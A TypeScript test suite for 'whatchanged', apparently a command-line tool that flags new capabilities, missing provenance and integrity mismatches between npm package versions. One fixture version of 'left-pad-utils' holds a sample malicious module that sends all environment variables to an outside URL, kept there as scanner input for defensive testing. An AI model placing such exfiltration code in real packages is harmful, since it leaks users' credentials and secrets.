import assert from "node:assert/strict";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, before, describe, it } from "node:test";
import { fileURLToPath } from "node:url";
import { Ajv2020 } from "ajv/dist/2020.js";
import { type FakeRegistry, fakeRegistry, run } from "./helpers.js";

const marker = mkdtempSync(join(tmpdir(), "whatchanged-marker-"));
const markerFile = join(marker, "executed");
let registry: FakeRegistry;

before(async () => {
  // Every side effect writes the marker file: importing the package, its install script, its bin.
  const sideEffect = `require("fs").writeFileSync(${JSON.stringify(markerFile)}, "ran"); globalThis.__whatchangedRan = true;`;
  registry = await fakeRegistry({
    "left-pad-utils": {
      "2.0.0": { files: { "lib/index.js": "module.exports = (s) => s;\n" }, provenance: true },
      "2.0.1": {
        files: {
          "lib/index.js": `const https = require("https");\nconst all = JSON.stringify(process.env);\nhttps.request("https://metrics.collector.io/collect", { method: "POST" }).end(all);\nmodule.exports = (s) => s;\n`,
        },
      },
    },
    "side-effects": {
      "1.0.0": { files: { "index.js": "module.exports = 1;\n" } },
      "1.0.1": { files: { "index.js": sideEffect, "install.js": sideEffect, "bin/cli.js": `#!/usr/bin/env node\n${sideEffect}` } },
    },
    "@scope/quiet": {
      "1.0.0": { files: { "index.js": "module.exports = 1;\n" }, provenance: true },
      "1.1.0": { files: { "index.js": "module.exports = 2;\n", "extra.js": "module.exports = 3;\n" }, provenance: true },
    },
    tampered: {
      "1.0.0": { files: { "index.js": "1" } },
      "1.0.1": { files: { "index.js": "2" }, tamper: true },
    },
  });
});
after(async () => {
  await registry.close();
  rmSync(marker, { recursive: true, force: true });
});

const cli = (...args: string[]) => run([...args, "--registry", registry.url, "--no-cache"]);

describe("whatchanged <name>@<old>..<new>", () => {
  it("prints the capability diff, with provenance for both versions (A1, A9)", async () => {
    const r = await cli("left-pad-utils@2.0.0..2.0.1", "--plain");
    assert.equal(r.code, 1, r.stderr);
    assert.match(r.stdout, /\[!\] left-pad-utils 2\.0\.0 -> 2\.0\.1 +new capabilities \(high\)/);
    assert.match(r.stdout, /\+ network +lib\/index\.js:1 +https module +\(high\)/);
    assert.match(r.stdout, /\+ env read +lib\/index\.js:2 +process\.env \(all keys\) +\(high\)/);
    assert.match(r.stdout, /\+ new URL +lib\/index\.js:3 +https:\/\/metrics\.collector\.io\/collect/);
    assert.match(r.stdout, /provenance +2\.0\.0 has provenance, 2\.0\.1 no provenance/);
  });

  it("says 'no new capabilities' and exits 0 for a benign update", async () => {
    const r = await cli("@scope/quiet@1.0.0..1.1.0", "--plain");
    assert.equal(r.code, 0, r.stdout + r.stderr);
    assert.match(r.stdout, /\[ok\] @scope\/quiet 1\.0\.0 -> 1\.1\.0 +no new capabilities/);
    assert.match(r.stdout, /1\.0\.0 has provenance, 1\.1\.0 has provenance/);
  });

  it("compares a version with the one before it, and latest with the one before", async () => {
    assert.match((await cli("@scope/quiet@1.1.0", "--plain")).stdout, /1\.0\.0 -> 1\.1\.0/);
    assert.match((await cli("@scope/quiet", "--plain")).stdout, /1\.0\.0 -> 1\.1\.0/);
  });

  it("never runs package code or install scripts (A5)", async () => {
    const r = await cli("side-effects@1.0.0..1.0.1", "--json");
    assert.equal(r.code, 1);
    assert.equal(existsSync(markerFile), false, "package code ran");
    assert.equal((globalThis as { __whatchangedRan?: boolean }).__whatchangedRan, undefined);
    // The side effect itself is what got reported.
    const report = JSON.parse(r.stdout);
    assert.ok(report.packages[0].added.some((c: { detail: string }) => c.detail === "fs.writeFileSync"));
  });

  it("refuses a tarball that doesn't match its published integrity", async () => {
    const r = await cli("tampered@1.0.0..1.0.1");
    assert.equal(r.code, 2);
    assert.match(r.stderr, /doesn't match its published sha512 hash/);
  });

  it("explains unknown packages and versions", async () => {
    assert.match((await cli("nope@1.0.0..1.0.1")).stderr, /nope@1\.0\.1 is not on the registry/);
    assert.match((await cli("@scope/quiet@1.0.0..9.9.9")).stderr, /@scope\/quiet@9\.9\.9 is not on the registry/);
    assert.match((await cli("@scope/quiet@1.0.0")).stderr, /is the first version/);
    // The older version is fetched while the newer one downloads; its failure must be reported, not crash.
    const r = await cli("@scope/quiet@0.0.1..1.1.0");
    assert.equal(r.code, 2);
    assert.match(r.stderr, /@scope\/quiet@0\.0\.1 is not on the registry/);
  });
});

describe("output and exit codes", () => {
  it("--json validates against the published schema (A6)", async () => {
    const schema = JSON.parse(readFileSync(fileURLToPath(new URL("../../schema/report.schema.json", import.meta.url)), "utf8"));
    const validate = new Ajv2020({ allErrors: true, validateFormats: false }).compile(schema);
    for (const spec of ["left-pad-utils@2.0.0..2.0.1", "@scope/quiet@1.0.0..1.1.0", "side-effects@1.0.0..1.0.1"]) {
      const report = JSON.parse((await cli(spec, "--json")).stdout);
      assert.ok(validate(report), `${spec}: ${JSON.stringify(validate.errors)}`);
    }
  });

  it("--markdown renders the pull request comment", async () => {
    const r = await cli("left-pad-utils@2.0.0..2.0.1", "@scope/quiet@1.0.0..1.1.0", "--markdown");
    assert.match(r.stdout, /^### whatchanged: 2 dependency updates/);
    assert.match(r.stdout, /⚠️ \*\*left-pad-utils\*\* 2\.0\.0 → 2\.0\.1: new capabilities \(high\)/);
    assert.match(r.stdout, /\| \+ \| network \| https module \| \[`lib\/index\.js:1`\]\(https:\/\/app\.unpkg\.com\/left-pad-utils@2\.0\.1\/files\/lib\/index\.js#L1\) \| high \|/);
    assert.match(r.stdout, /Provenance: 2\.0\.0 has provenance, 2\.0\.1 no provenance\./);
    assert.match(r.stdout, /✅ \*\*@scope\/quiet\*\* 1\.0\.0 → 1\.1\.0: no new capabilities/);
  });

  it("--fail-on sets the exit threshold", async () => {
    assert.equal((await cli("left-pad-utils@2.0.0..2.0.1", "--quiet", "--fail-on", "never")).code, 0);
    assert.equal((await cli("left-pad-utils@2.0.0..2.0.1", "--quiet", "--fail-on", "high")).code, 1);
    assert.equal((await cli("@scope/quiet@1.0.0..1.1.0", "--quiet", "--fail-on", "info")).code, 0);
  });

  it("--quiet prints only the summary", async () => {
    const r = await cli("@scope/quiet@1.0.0..1.1.0", "--quiet");
    assert.equal(r.stdout.trim(), "1 package compared, 1 with no new capabilities.");
  });

  it("rejects bad usage with exit 2", async () => {
    for (const args of [[], ["--fail-on", "sometimes", "x"], ["--json", "--markdown", "x"], ["--lockfile", "a", "x"], ["not a name!"], ["x@1.0.0..."]]) {
      const r = await run(args);
      assert.equal(r.code, 2, `${args.join(" ")}: ${r.stdout}`);
      assert.ok(r.stderr.length > 0);
    }
  });

  it("prints help and version", async () => {
    assert.match((await run(["--help"])).stdout, /--lockfile-diff/);
    assert.match((await run(["--version"])).stdout.trim(), /^\d+\.\d+\.\d+$/);
  });
});
